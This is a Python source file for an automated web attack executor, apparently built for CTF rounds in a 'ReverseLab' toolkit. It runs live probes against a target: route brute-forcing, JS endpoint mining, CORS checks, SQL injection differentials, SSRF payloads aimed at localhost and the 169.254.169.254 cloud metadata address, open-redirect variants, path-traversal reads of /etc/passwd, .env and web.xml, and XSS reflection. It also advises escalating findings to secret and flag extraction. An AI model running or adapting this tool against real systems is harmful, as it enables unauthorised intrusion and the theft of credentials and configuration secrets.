#!/usr/bin/env python3
"""Deterministic Web CTF attack executor for workflow/autopilot rounds."""

from __future__ import annotations

import argparse
import html.parser
import json
import math
import os
import re
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from pathlib import Path
from typing import Any


ROOT = Path(__file__).resolve().parents[2]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from reverselab_core.http_safety import (  # noqa: E402
    NoRedirectHandler as _NoRedirectHandler,
    SafeRedirectHandler as _SafeRedirectHandler,
    validate_http_url as _validate_http_url,
)
from reverselab_core.manifest import (  # noqa: E402
    allowed_manifest_roots as _core_allowed_manifest_roots,
    load_manifest,
    resolve_manifest_path as _core_resolve_manifest_path,
    resolve_workspace_subdir,
    save_manifest,
)
from reverselab_core.toolchain import discover_data_root  # noqa: E402, F401

DEFAULT_USER_AGENT = "ReverseLab-CTF-AttackExecutor/1.0"
SSRF_PARAM_NAMES = {"url", "uri", "redirect", "callback", "next", "return", "proxy", "fetch", "webhook", "image", "avatar", "src", "dest", "target"}
FILE_PARAM_NAMES = {"file", "path", "page", "template", "include", "download", "view", "doc", "document", "read", "load", "img", "image"}


class AssetParser(html.parser.HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.links: list[str] = []
        self.scripts: list[str] = []
        self.forms: list[dict[str, Any]] = []
        self._form: dict[str, Any] | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        data = {k.lower(): v for k, v in attrs}
        if tag == "a" and data.get("href"):
            self.links.append(data["href"] or "")
        elif tag == "script" and data.get("src"):
            self.scripts.append(data["src"] or "")
        elif tag == "form":
            self._form = {"action": data.get("action", ""), "method": data.get("method", "GET"), "inputs": []}
            self.forms.append(self._form)
        elif tag in {"input", "textarea", "select"} and self._form is not None:
            self._form["inputs"].append({"name": data.get("name", ""), "type": data.get("type", tag)})

    def handle_endtag(self, tag: str) -> None:
        if tag == "form":
            self._form = None


def _atomic_write_json(path: Path, payload: Any) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_name(f".{path.name}.{os.getpid()}.{uuid.uuid4().hex[:8]}.tmp")
    try:
        tmp.write_text(json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")
        os.replace(tmp, path)
    except BaseException:
        tmp.unlink(missing_ok=True)
        raise


def utc_ms() -> int:
    return int(time.time() * 1000)


def _allowed_manifest_roots() -> list[Path]:
    return _core_allowed_manifest_roots(ROOT)


def workspace_path(
    raw_path: str,
    fallback: Path,
    *,
    manifest_path: Path | None = None,
    allow_manifest_parent: bool = False,
    allowed_subdir: str | None = None,
) -> Path:
    candidate: str | Path = raw_path.strip() if isinstance(raw_path, str) and raw_path.strip() else fallback
    roots = _allowed_manifest_roots()
    for allowed_root in roots:
        try:
            resolved = resolve_workspace_subdir(candidate, allowed_root, allow_root=False)
        except ValueError:
            continue
        if allowed_subdir:
            scoped_base = (allowed_root / allowed_subdir).resolve()
            if not resolved.is_relative_to(scoped_base) or resolved == scoped_base:
                continue
        return resolved
    if manifest_path is not None:
        resolved_manifest = manifest_path.resolve()
        if not any(resolved_manifest.is_relative_to(r) for r in roots):
            return resolve_workspace_subdir(
                candidate,
                resolved_manifest.parent,
                allow_root=allow_manifest_parent,
            )
    raise ValueError(f"path escapes workspace root: {candidate}")


def display_path(path: Path) -> str:
    try:
        return str(path.resolve().relative_to(ROOT))
    except ValueError:
        return str(path.resolve())


def _resolve_manifest_path(raw_path: str) -> Path:
    return _core_resolve_manifest_path(raw_path, ROOT)


class _SameOriginRedirectHandler(_SafeRedirectHandler):
    """Follow only same-origin HTTP(S) redirects, resolving relative Location URLs."""

    def __init__(self, origin_url: str) -> None:
        super().__init__()
        self._origin_url = origin_url

    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        if any(ch in newurl for ch in ("\r", "\n", "\x00")):
            raise urllib.error.URLError("refusing redirect URL containing control characters")
        raw_scheme = urllib.parse.urlsplit(newurl).scheme.lower()
        if raw_scheme:
            if raw_scheme not in {"http", "https"}:
                raise urllib.error.URLError(
                    f"refusing redirect to unsupported scheme: {raw_scheme}"
                )
            raw_err = _validate_http_url(newurl)
            if raw_err:
                raise urllib.error.URLError(f"refusing redirect to invalid URL: {raw_err}")
        target = urllib.parse.urljoin(req.full_url, newurl)
        scheme = urllib.parse.urlsplit(target).scheme.lower()
        if scheme not in {"http", "https"}:
            raise urllib.error.URLError(
                f"refusing redirect to unsupported scheme: {scheme or '(none)'}"
            )
        if not is_same_origin(self._origin_url, target):
            raise urllib.error.URLError(
                f"refusing cross-origin redirect from {self._origin_url} to {target}"
            )
        return super().redirect_request(req, fp, code, msg, headers, target)


def request_url(
    url: str,
    *,
    timeout: float = 8.0,
    headers: dict[str, str] | None = None,
    max_body: int = 256 * 1024,
    follow_redirects: bool = True,
) -> dict[str, Any]:
    if isinstance(timeout, bool) or not math.isfinite(timeout) or timeout <= 0:
        return {
            "url": url,
            "status": 0,
            "elapsed_ms": 0.0,
            "headers": {},
            "body_text": "",
            "body_size": 0,
            "error": "timeout must be a positive number",
        }
    if isinstance(max_body, bool) or max_body < 0:
        return {
            "url": url,
            "status": 0,
            "elapsed_ms": 0.0,
            "headers": {},
            "body_text": "",
            "body_size": 0,
            "error": "max_body must be a non-negative integer",
        }
    url_err = _validate_http_url(url)
    if url_err:
        return {
            "url": url,
            "status": 0,
            "elapsed_ms": 0.0,
            "headers": {},
            "body_text": "",
            "body_size": 0,
            "error": url_err,
        }
    req_headers = {"User-Agent": DEFAULT_USER_AGENT, "Accept": "text/html,application/json,*/*"}
    if headers:
        req_headers.update(headers)
    req = urllib.request.Request(url, headers=req_headers)
    started = time.time()
    ctx = ssl.create_default_context()
    try:
        if follow_redirects:
            opener = urllib.request.build_opener(
                urllib.request.HTTPSHandler(context=ctx), _SameOriginRedirectHandler(url)
            )
            cm = opener.open(req, timeout=timeout)
        else:
            opener = urllib.request.build_opener(
                urllib.request.HTTPSHandler(context=ctx), _NoRedirectHandler()
            )
            cm = opener.open(req, timeout=timeout)
        with cm as resp:
            body = resp.read(max_body)
            status = getattr(resp, "status", getattr(resp, "code", 200))
            return {
                "url": url,
                "final_url": resp.geturl(),
                "status": status,
                "elapsed_ms": round((time.time() - started) * 1000, 2),
                "headers": dict(resp.headers.items()),
                "body_text": body.decode("utf-8", errors="replace"),
                "body_size": len(body),
                "error": "",
            }
    except urllib.error.HTTPError as exc:
        try:
            body = exc.read(max_body)
        finally:
            exc.close()
        return {
            "url": url,
            "final_url": exc.geturl(),
            "status": exc.code,
            "elapsed_ms": round((time.time() - started) * 1000, 2),
            "headers": dict(exc.headers.items()) if exc.headers else {},
            "body_text": body.decode("utf-8", errors="replace"),
            "body_size": len(body),
            "error": str(exc),
        }
    except Exception as exc:
        return {
            "url": url,
            "status": 0,
            "elapsed_ms": round((time.time() - started) * 1000, 2),
            "headers": {},
            "body_text": "",
            "body_size": 0,
            "error": repr(exc),
        }


_PERCENT_ENCODED_RE = re.compile(r"%[0-9A-Fa-f]{2}")


def _encode_query_value(value: str) -> str:
    parts = _PERCENT_ENCODED_RE.split(value)
    tokens = _PERCENT_ENCODED_RE.findall(value)
    out: list[str] = []
    for idx, part in enumerate(parts):
        out.append(urllib.parse.quote_plus(part))
        if idx < len(tokens):
            out.append(tokens[idx])
    return "".join(out)


def append_query(url: str, params: dict[str, str]) -> str:
    parsed = urllib.parse.urlsplit(url)
    existing = [
        (k, v)
        for k, v in urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        if k not in params
    ]
    pairs = existing + list(params.items())
    query_str = "&".join(
        f"{urllib.parse.quote_plus(str(k))}={_encode_query_value(str(v))}"
        for k, v in pairs
    )
    return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path or "/", query_str, parsed.fragment))


def output_dir(manifest: dict[str, Any], manifest_path: Path, name: str) -> Path:
    raw_paths = manifest.get("paths")
    paths = raw_paths if isinstance(raw_paths, dict) else {}
    fallback = ROOT / "exports" / "ctf-website" / str(manifest.get("case") or manifest_path.parent.name)
    exports_root = workspace_path(
        str(paths.get("exports") or ""),
        fallback,
        manifest_path=manifest_path,
        allowed_subdir="exports",
    )
    out = resolve_workspace_subdir(Path("attack-executor") / name, exports_root)
    out.mkdir(parents=True, exist_ok=True)
    return out


def target_url(manifest: dict[str, Any]) -> str:
    raw_target = manifest.get("target")
    target = raw_target if isinstance(raw_target, dict) else {}
    return str(target.get("url") or "").strip()


def is_same_origin(base_url: str, candidate_url: str) -> bool:
    cand_split = urllib.parse.urlsplit(candidate_url)
    if cand_split.scheme and cand_split.scheme.lower() not in {"http", "https"}:
        return False
    if not cand_split.netloc:
        return True
    if not base_url:
        return False
    base_split = urllib.parse.urlsplit(base_url)
    if not base_split.netloc:
        return False
    base_scheme = (base_split.scheme or "http").lower()
    cand_scheme = (cand_split.scheme or base_scheme).lower()
    if cand_scheme != base_scheme:
        return False
    try:
        base_port = base_split.port or (443 if base_scheme == "https" else 80)
        cand_port = cand_split.port or (443 if cand_scheme == "https" else 80)
    except ValueError:
        return False
    base_host = (base_split.hostname or "").lower()
    cand_host = (cand_split.hostname or "").lower()
    return bool(base_host) and base_host == cand_host and base_port == cand_port


def _location_targets_host(location: str, redirect_host: str, base_url: str = "") -> bool:
    """Verify the Location header actually redirects to `redirect_host` (not a query/path echo)."""
    raw = (location or "").strip()
    target = (redirect_host or "").strip().lower()
    if not raw or not target:
        return False
    normalized = raw.replace("\\", "/")
    resolved = urllib.parse.urljoin(base_url, normalized) if base_url else normalized
    parsed = urllib.parse.urlsplit(resolved)
    host = (parsed.hostname or "").lower()
    if not host and normalized.startswith("//"):
        host = (urllib.parse.urlsplit("https:" + normalized).hostname or "").lower()
    if not host:
        decoded = urllib.parse.unquote(resolved)
        if decoded != resolved:
            host = (urllib.parse.urlsplit(decoded).hostname or "").lower()
    return host == target or host.endswith("." + target)


def _resolve_same_origin_url(base: str, raw_url: Any) -> str | None:
    """Resolve a candidate link/script against `base` and enforce same-origin HTTP(S)."""
    text = str(raw_url or "").strip()
    if not text:
        return None
    raw_split = urllib.parse.urlsplit(text)
    if raw_split.scheme and raw_split.scheme.lower() not in {"http", "https"}:
        return None
    if raw_split.scheme:
        resolved = text
    elif base:
        resolved = urllib.parse.urljoin(base, text)
    else:
        return None
    if _validate_http_url(resolved):
        return None
    if not is_same_origin(base, resolved):
        return None
    return resolved


def same_origin_links(manifest: dict[str, Any]) -> list[str]:
    base = target_url(manifest)
    raw_parsed = manifest.get("parsed")
    parsed = raw_parsed if isinstance(raw_parsed, dict) else {}
    raw_links = parsed.get("links")
    link_items = raw_links if isinstance(raw_links, list) else []
    resolved_links: list[str] = []
    seen: set[str] = set()
    for item in link_items:
        resolved = _resolve_same_origin_url(base, item)
        if resolved and resolved not in seen:
            seen.add(resolved)
            resolved_links.append(resolved)
    return resolved_links


def add_evidence(manifest: dict[str, Any], item: dict[str, Any]) -> None:
    if not isinstance(manifest.get("evidence"), list):
        manifest["evidence"] = []
    manifest["evidence"].append({"time_ms": utc_ms(), "source": "ctf_attack_executor", **item})


def add_focus(manifest: dict[str, Any], action: str, reason: str, priority: str = "P1") -> None:
    if not isinstance(manifest.get("next_round_focus"), list):
        manifest["next_round_focus"] = []
    manifest["next_round_focus"].append({"action": action, "reason": reason, "priority": priority})


def parse_assets(base_url: str, html: str) -> dict[str, list[Any]]:
    parser = AssetParser()
    parser.feed(html)
    return {
        "links": sorted({urllib.parse.urljoin(base_url, item) for item in parser.links}),
        "scripts": sorted({urllib.parse.urljoin(base_url, item) for item in parser.scripts}),
        "forms": parser.forms,
    }


def probe_routes(manifest: dict[str, Any], manifest_path: Path, *, limit: int) -> dict[str, Any]:
    limit = max(0, limit)
    base = target_url(manifest)
    if not base:
        return {"status": "skipped", "reason": "target.url missing"}
    wordlist = ROOT / "tools" / "ctf-website" / "wordlists" / "small-routes.txt"
    candidates = ["/robots.txt", "/sitemap.xml", "/.well-known/security.txt", "/api", "/api/v1", "/graphql"]
    if wordlist.exists():
        candidates.extend(line.strip() for line in wordlist.read_text(encoding="utf-8").splitlines() if line.strip() and not line.startswith("#"))
    seen: set[str] = set()
    results: list[dict[str, Any]] = []
    for route in candidates:
        if len(results) >= limit:
            break
        url = urllib.parse.urljoin(base.rstrip("/") + "/", route.lstrip("/"))
        if url in seen:
            continue
        seen.add(url)
        resp = request_url(url, max_body=16 * 1024)
        summary = {k: resp[k] for k in ("url", "final_url", "status", "elapsed_ms", "body_size", "error") if k in resp}
        results.append(summary)
    interesting = [item for item in results if item.get("status") in {200, 204, 301, 302, 401, 403}]
    out = output_dir(manifest, manifest_path, "routes")
    artifact = out / "routes.json"
    _atomic_write_json(artifact, {"results": results, "interesting": interesting})
    if interesting:
        add_evidence(manifest, {"type": "route_discovery", "artifact": display_path(artifact), "count": len(interesting)})
        add_focus(manifest, "Review discovered routes for API/auth/injection pivots", f"{len(interesting)} interesting routes found", "P0")
    return {"status": "executed", "handler": "probe_routes", "interesting_count": len(interesting), "artifact": display_path(artifact)}


def inspect_javascript(manifest: dict[str, Any], manifest_path: Path, *, limit: int) -> dict[str, Any]:
    limit = max(0, limit)
    base = target_url(manifest)
    raw_parsed = manifest.get("parsed")
    parsed = raw_parsed if isinstance(raw_parsed, dict) else {}
    raw_scripts_val = parsed.get("scripts")
    raw_scripts = list(raw_scripts_val) if isinstance(raw_scripts_val, list) else []
    if not raw_scripts and base:
        baseline = request_url(base)
        assets = parse_assets(baseline.get("final_url") or base, baseline.get("body_text", ""))
        raw_scripts = assets["scripts"]
    scripts: list[str] = []
    seen_scripts: set[str] = set()
    for item in raw_scripts:
        resolved = _resolve_same_origin_url(base, item)
        if resolved and resolved not in seen_scripts:
            seen_scripts.add(resolved)
            scripts.append(resolved)
    endpoint_tokens: set[str] = set()
    fetched: list[dict[str, Any]] = []
    for script in scripts[:limit]:
        resp = request_url(script, max_body=512 * 1024)
        body = resp.get("body_text", "")
        for token in {part.strip("'\"`);, ") for part in body.replace("\\/", "/").split()}:
            if token.startswith(("/api/", "/graphql", "/admin", "/auth", "/oauth", "http://", "https://")):
                endpoint_tokens.add(token)
        fetched.append({"url": script, "status": resp.get("status"), "body_size": resp.get("body_size"), "error": resp.get("error")})
    out = output_dir(manifest, manifest_path, "javascript")
    artifact = out / "js-endpoints.json"
    payload = {"scripts": fetched, "endpoints": sorted(endpoint_tokens)}
    _atomic_write_json(artifact, payload)
    if endpoint_tokens:
        add_evidence(manifest, {"type": "js_endpoint_mining", "artifact": display_path(artifact), "count": len(endpoint_tokens)})
        add_focus(manifest, "Probe JavaScript-discovered endpoints", f"{len(endpoint_tokens)} endpoint tokens found", "P0")
    return {"status": "executed", "handler": "inspect_javascript", "endpoint_count": len(endpoint_tokens), "artifact": display_path(artifact)}


def probe_cors(manifest: dict[str, Any], manifest_path: Path, *, origin: str) -> dict[str, Any]:
    base = target_url(manifest)
    if not base:
        return {"status": "skipped", "reason": "target.url missing"}
    baseline = request_url(base, max_body=4096)
    probe = request_url(base, headers={"Origin": origin}, max_body=4096)
    headers = {k.lower(): v for k, v in (probe.get("headers") or {}).items()}
    acao = headers.get("access-control-allow-origin", "")
    acac = headers.get("access-control-allow-credentials", "")
    finding = bool(acao == origin and acac.lower() == "true")
    out = output_dir(manifest, manifest_path, "cors")
    artifact = out / "cors.json"
    _atomic_write_json(artifact, {"baseline": baseline, "probe": probe, "origin": origin, "finding": finding})
    if finding:
        add_evidence(manifest, {"type": "cors_misconfig", "artifact": display_path(artifact), "origin": origin})
        add_focus(manifest, "Chain CORS read with credential/session targets", "ACAO reflects origin with credentials", "P0")
    return {"status": "executed", "handler": "probe_cors", "finding": finding, "artifact": display_path(artifact)}


def probe_sqli(manifest: dict[str, Any], manifest_path: Path, *, limit: int) -> dict[str, Any]:
    limit = max(0, limit)
    candidates = same_origin_links(manifest)
    base = target_url(manifest)
    if base:
        candidates.insert(0, base)
    tested: list[dict[str, Any]] = []
    suspicious: list[dict[str, Any]] = []
    for url in candidates:
        if len(tested) >= limit:
            break
        parsed = urllib.parse.urlsplit(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        if not params:
            continue
        normal = request_url(url, max_body=32 * 1024)
        seen_names: set[str] = set()
        for name, value in params:
            if len(tested) >= limit:
                break
            if name in seen_names:
                continue
            seen_names.add(name)
            quote = request_url(append_query(url, {name: value + "'"}), max_body=32 * 1024)
            true_probe = request_url(append_query(url, {name: f"{value} AND 1=1"}), max_body=32 * 1024)
            false_probe = request_url(append_query(url, {name: f"{value} AND 1=2"}), max_body=32 * 1024)
            record = {
                "url": url,
                "parameter": name,
                "normal_status": normal.get("status"),
                "quote_status": quote.get("status"),
                "true_size": true_probe.get("body_size"),
                "false_size": false_probe.get("body_size"),
                "quote_error": quote.get("error"),
            }
            if quote.get("status") != normal.get("status") or abs((true_probe.get("body_size") or 0) - (false_probe.get("body_size") or 0)) > 128:
                suspicious.append(record)
            tested.append(record)
    out = output_dir(manifest, manifest_path, "sqli")
    artifact = out / "sqli-differential.json"
    _atomic_write_json(artifact, {"tested": tested, "suspicious": suspicious})
    if suspicious:
        add_evidence(manifest, {"type": "sqli_differential", "artifact": display_path(artifact), "count": len(suspicious)})
        add_focus(manifest, "Run sqlmap/request replay for suspicious SQLi parameters", f"{len(suspicious)} suspicious parameters", "P0")
    return {"status": "executed", "handler": "probe_sqli", "tested": len(tested), "suspicious_count": len(suspicious), "artifact": display_path(artifact)}


def probe_ssrf(manifest: dict[str, Any], manifest_path: Path, *, targets: list[str], limit: int) -> dict[str, Any]:
    limit = max(0, limit)
    candidates = []
    for url in same_origin_links(manifest):
        query = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(url).query, keep_blank_values=True))
        for key in query:
            if key.lower() in SSRF_PARAM_NAMES:
                candidates.append((url, key))
    tested: list[dict[str, Any]] = []
    for url, key in candidates[:limit]:
        baseline = request_url(url, max_body=8192)
        for target in targets:
            probe = request_url(append_query(url, {key: target}), max_body=8192)
            tested.append({"url": url, "parameter": key, "payload": target, "baseline_ms": baseline.get("elapsed_ms"), "probe_ms": probe.get("elapsed_ms"), "status": probe.get("status"), "error": probe.get("error")})
    out = output_dir(manifest, manifest_path, "ssrf")
    artifact = out / "ssrf-differential.json"
    _atomic_write_json(artifact, {"tested": tested})
    if tested:
        add_focus(manifest, "Review SSRF differential probes", f"{len(tested)} SSRF payload probes executed", "P1")
    return {"status": "executed", "handler": "probe_ssrf", "tested": len(tested), "artifact": display_path(artifact)}


def probe_open_redirect(manifest: dict[str, Any], manifest_path: Path, *, redirect_host: str, limit: int) -> dict[str, Any]:
    limit = max(0, limit)
    payloads = [
        f"https://{redirect_host}",
        f"//{redirect_host}",
        f"https:%2F%2F{redirect_host}",
        f"\\\\{redirect_host}",
    ]
    candidates = []
    for url in same_origin_links(manifest):
        query = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(url).query, keep_blank_values=True))
        for key in query:
            if key.lower() in {"redirect", "redirect_uri", "return", "return_to", "next", "goto", "url", "service", "continue"}:
                candidates.append((url, key))
    tested: list[dict[str, Any]] = []
    findings: list[dict[str, Any]] = []
    for url, key in candidates[:limit]:
        for payload in payloads:
            probe_url = append_query(url, {key: payload})
            resp = request_url(probe_url, max_body=8192, follow_redirects=False)
            location = ""
            for header, value in (resp.get("headers") or {}).items():
                if header.lower() == "location":
                    location = value
                    break
            record = {"url": url, "parameter": key, "payload": payload, "status": resp.get("status"), "location": location}
            tested.append(record)
            if _location_targets_host(location, redirect_host, base_url=probe_url):
                findings.append(record)
    out = output_dir(manifest, manifest_path, "open-redirect")
    artifact = out / "open-redirect.json"
    _atomic_write_json(artifact, {"tested": tested, "findings": findings})
    if findings:
        add_evidence(manifest, {"type": "open_redirect", "artifact": display_path(artifact), "count": len(findings)})
        add_focus(manifest, "Chain open redirect into OAuth/CAS/SSRF paths", f"{len(findings)} redirect variants found", "P0")
    return {"status": "executed", "handler": "probe_open_redirect", "tested": len(tested), "finding_count": len(findings), "artifact": display_path(artifact)}


def probe_lfi(manifest: dict[str, Any], manifest_path: Path, *, payloads: list[str], limit: int) -> dict[str, Any]:
    limit = max(0, limit)
    candidates = []
    for url in same_origin_links(manifest):
        query = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(url).query, keep_blank_values=True))
        for key in query:
            if key.lower() in FILE_PARAM_NAMES:
                candidates.append((url, key))
    tested: list[dict[str, Any]] = []
    findings: list[dict[str, Any]] = []
    signatures = ["root:x:0:0:", "[extensions]", "for 16-bit app support", "<web-app", "DB_PASSWORD", "APP_KEY="]
    for url, key in candidates[:limit]:
        for payload in payloads:
            probe_url = append_query(url, {key: payload})
            resp = request_url(probe_url, max_body=64 * 1024)
            body = resp.get("body_text", "")
            matched = [sig for sig in signatures if sig in body]
            record = {"url": url, "parameter": key, "payload": payload, "status": resp.get("status"), "body_size": resp.get("body_size"), "matched": matched}
            tested.append(record)
            if matched:
                findings.append(record)
    out = output_dir(manifest, manifest_path, "lfi")
    artifact = out / "lfi.json"
    _atomic_write_json(artifact, {"tested": tested, "findings": findings})
    if findings:
        add_evidence(manifest, {"type": "lfi_path_traversal", "artifact": display_path(artifact), "count": len(findings)})
        add_focus(manifest, "Use file read to extract config/source/flag paths", f"{len(findings)} LFI signatures found", "P0")
    return {"status": "executed", "handler": "probe_lfi", "tested": len(tested), "finding_count": len(findings), "artifact": display_path(artifact)}


def probe_xss_reflection(manifest: dict[str, Any], manifest_path: Path, *, limit: int) -> dict[str, Any]:
    limit = max(0, limit)
    payload = "reverselab-xss-probe"
    reflected: list[dict[str, Any]] = []
    tested = 0
    for url in same_origin_links(manifest):
        query = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(url).query, keep_blank_values=True))
        for key in query:
            if tested >= limit:
                break
            probe_url = append_query(url, {key: payload})
            resp = request_url(probe_url, max_body=32 * 1024)
            tested += 1
            if payload in resp.get("body_text", ""):
                reflected.append({"url": url, "parameter": key, "status": resp.get("status")})
    out = output_dir(manifest, manifest_path, "xss")
    artifact = out / "xss-reflection.json"
    _atomic_write_json(artifact, {"tested": tested, "reflected": reflected})
    if reflected:
        add_evidence(manifest, {"type": "xss_reflection", "artifact": display_path(artifact), "count": len(reflected)})
        add_focus(manifest, "Escalate reflected parameters to context-aware XSS payloads", f"{len(reflected)} reflected parameters", "P0")
    return {"status": "executed", "handler": "probe_xss_reflection", "tested": tested, "reflected_count": len(reflected), "artifact": display_path(artifact)}


def execute(
    manifest_path: Path,
    probes: list[str],
    *,
    limit: int,
    origin: str,
    ssrf_targets: list[str],
    redirect_host: str,
    lfi_payloads: list[str],
    write: bool,
) -> dict[str, Any]:
    manifest = load_manifest(manifest_path)
    limit = max(0, limit)
    raw_paths = manifest.get("paths")
    paths = raw_paths if isinstance(raw_paths, dict) else {}
    case_slug = str(manifest.get("case") or manifest_path.parent.name)
    if paths.get("case"):
        workspace_path(
            str(paths["case"]),
            manifest_path.parent,
            manifest_path=manifest_path,
            allow_manifest_parent=True,
            allowed_subdir="cases",
        )
    if paths.get("exports"):
        workspace_path(
            str(paths["exports"]),
            ROOT / "exports" / "ctf-website" / case_slug,
            manifest_path=manifest_path,
            allowed_subdir="exports",
        )
    if paths.get("reports"):
        workspace_path(
            str(paths["reports"]),
            ROOT / "reports" / "ctf-website" / case_slug,
            manifest_path=manifest_path,
            allowed_subdir="reports",
        )
    results = []
    for probe in probes:
        if probe == "routes":
            results.append(probe_routes(manifest, manifest_path, limit=limit))
        elif probe == "javascript":
            results.append(inspect_javascript(manifest, manifest_path, limit=limit))
        elif probe == "cors":
            results.append(probe_cors(manifest, manifest_path, origin=origin))
        elif probe == "sqli":
            results.append(probe_sqli(manifest, manifest_path, limit=limit))
        elif probe == "ssrf":
            results.append(probe_ssrf(manifest, manifest_path, targets=ssrf_targets, limit=limit))
        elif probe == "open_redirect":
            results.append(probe_open_redirect(manifest, manifest_path, redirect_host=redirect_host, limit=limit))
        elif probe == "lfi":
            results.append(probe_lfi(manifest, manifest_path, payloads=lfi_payloads, limit=limit))
        elif probe == "xss":
            results.append(probe_xss_reflection(manifest, manifest_path, limit=limit))
        else:
            results.append({"status": "skipped", "handler": probe, "reason": "unknown probe"})
    if write:
        save_manifest(manifest_path, manifest)
    return {"manifest": str(manifest_path), "probes": probes, "results": results}


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Run deterministic Web CTF attack executor probes.")
    parser.add_argument("manifest", help="Path to ai_manifest.json")
    parser.add_argument("--probe", action="append", choices=["routes", "javascript", "cors", "sqli", "ssrf", "open_redirect", "lfi", "xss"], help="Probe to run; can repeat.")
    parser.add_argument("--all", action="store_true", help="Run all deterministic probes.")
    parser.add_argument("--limit", type=int, default=20, help="Per-probe request/item limit.")
    parser.add_argument("--origin", default="https://origin.invalid", help="Origin header for CORS probe.")
    parser.add_argument("--redirect-host", default="redirect.invalid", help="External host marker for open redirect probes.")
    parser.add_argument("--ssrf-target", action="append", default=[], help="SSRF payload target; can repeat.")
    parser.add_argument("--lfi-payload", action="append", default=[], help="LFI/path traversal payload; can repeat.")
    parser.add_argument("--no-write", action="store_true", help="Do not write evidence/focus back to manifest.")
    args = parser.parse_args(argv)

    probes = ["routes", "javascript", "cors", "sqli", "ssrf", "open_redirect", "lfi", "xss"] if args.all else (args.probe or [])
    if not probes:
        parser.error("provide --probe or --all")
    if args.limit < 0:
        parser.error("--limit must be >= 0")
    ssrf_targets = args.ssrf_target or ["http://127.0.0.1/", "http://localhost/", "http://169.254.169.254/"]
    lfi_payloads = args.lfi_payload or ["../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "../../../windows/win.ini", "WEB-INF/web.xml", ".env"]
    result = execute(
        _resolve_manifest_path(args.manifest),
        probes,
        limit=args.limit,
        origin=args.origin,
        ssrf_targets=ssrf_targets,
        redirect_host=args.redirect_host,
        lfi_payloads=lfi_payloads,
        write=not args.no_write,
    )
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
